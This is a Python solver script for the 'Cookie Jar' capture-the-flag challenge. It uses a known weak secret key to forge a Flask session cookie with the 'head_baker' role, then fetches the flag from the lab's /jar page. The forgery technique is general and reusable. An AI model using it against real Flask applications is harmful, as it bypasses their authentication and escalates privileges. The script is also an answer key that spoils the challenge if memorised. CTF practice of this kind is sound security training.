#!/usr/bin/env python3
"""
Cookie Jar CTF Challenge - Automated Solver
Exploits weak Flask secret key to forge session cookies
"""

import requests
import sys
from itsdangerous import URLSafeTimedSerializer

# Known secret key from the baker's note
SECRET_KEY = "snickerdoodle1987"

# Target role needed to access the flag
TARGET_ROLE = "head_baker"


def forge_session(secret_key, role):
    """
    Forge a Flask session cookie with the specified role
    
    Args:
        secret_key: The Flask app's secret key
        role: The role to set in the session
    
    Returns:
        Forged session cookie string
    """
    # Flask uses URLSafeTimedSerializer with 'cookie-session' as salt
    serializer = URLSafeTimedSerializer(
        secret_key,
        salt='cookie-session',
        serializer=None,  # Uses default JSON serializer
        signer_kwargs={'key_derivation': 'hmac', 'digest_method': None}
    )
    
    # Create session data
    session_data = {'role': role}
    
    # Sign the session
    signed_cookie = serializer.dumps(session_data)
    
    return signed_cookie


def decode_session(cookie, secret_key):
    """
    Decode a Flask session cookie (for verification)
    
    Args:
        cookie: The session cookie string
        secret_key: The Flask app's secret key
    
    Returns:
        Decoded session data
    """
    serializer = URLSafeTimedSerializer(
        secret_key,
        salt='cookie-session',
        serializer=None,
        signer_kwargs={'key_derivation': 'hmac', 'digest_method': None}
    )
    
    try:
        return serializer.loads(cookie)
    except Exception as e:
        return None


def solve_challenge(base_url):
    """
    Automatically solve the Cookie Jar challenge
    
    Args:
        base_url: Base URL of the challenge (e.g., http://localhost:5000)
    """
    print("=" * 60)
    print("Cookie Jar CTF Challenge - Automated Solver")
    print("=" * 60)
    print()
    
    # Step 1: Get initial session
    print("[*] Step 1: Connecting to the challenge...")
    try:
        session = requests.Session()
        response = session.get(base_url)
        response.raise_for_status()
        print(f"[+] Connected successfully to {base_url}")
    except Exception as e:
        print(f"[-] Failed to connect: {e}")
        return
    
    # Step 2: Check current role
    print("\n[*] Step 2: Checking current session...")
    if 'bakery_session' in session.cookies:
        current_cookie = session.cookies['bakery_session']
        current_session = decode_session(current_cookie, SECRET_KEY)
        if current_session:
            print(f"[+] Current role: {current_session.get('role', 'unknown')}")
        else:
            print("[!] Could not decode current session")
    else:
        print("[!] No session cookie found")
    
    # Step 3: Forge new session with head_baker role
    print(f"\n[*] Step 3: Forging session with role='{TARGET_ROLE}'...")
    try:
        forged_cookie = forge_session(SECRET_KEY, TARGET_ROLE)
        print(f"[+] Forged cookie: {forged_cookie[:50]}...")
        
        # Verify the forged cookie
        verified = decode_session(forged_cookie, SECRET_KEY)
        if verified and verified.get('role') == TARGET_ROLE:
            print(f"[+] Cookie verification successful: role={verified['role']}")
        else:
            print("[-] Cookie verification failed!")
            return
    except Exception as e:
        print(f"[-] Failed to forge cookie: {e}")
        return
    
    # Step 4: Access the cookie jar with forged session
    print("\n[*] Step 4: Accessing the cookie jar with forged credentials...")
    try:
        jar_url = f"{base_url.rstrip('/')}/jar"
        cookies = {'bakery_session': forged_cookie}
        response = requests.get(jar_url, cookies=cookies)
        
        if response.status_code == 200:
            print(f"[+] Successfully accessed /jar (Status: {response.status_code})")
        else:
            print(f"[-] Failed to access /jar (Status: {response.status_code})")
            return
    except Exception as e:
        print(f"[-] Failed to access /jar: {e}")
        return
    
    # Step 5: Extract the flag
    print("\n[*] Step 5: Extracting the flag...")
    try:
        # Look for COOKIES{...} pattern in response
        import re
        flag_pattern = r'COOKIES\{[^}]+\}'
        flags = re.findall(flag_pattern, response.text)
        
        if flags:
            flag = flags[0]
            print(f"\n{'=' * 60}")
            print(f"[+] FLAG FOUND: {flag}")
            print(f"{'=' * 60}")
        else:
            print("[-] Flag not found in response")
            print("[!] The page might be using JavaScript to display the flag")
            print("[!] Try visiting the /jar page manually with the forged cookie")
            print(f"\n[*] Forged cookie for manual use:")
            print(f"    {forged_cookie}")
    except Exception as e:
        print(f"[-] Error extracting flag: {e}")
    
    print("\n[*] Challenge solved!")


def main():
    """Main entry point"""
    if len(sys.argv) > 1:
        base_url = sys.argv[1]
    else:
        base_url = "http://localhost:5000"
    
    print(f"\nTarget: {base_url}\n")
    solve_challenge(base_url)


if __name__ == "__main__":
    main()
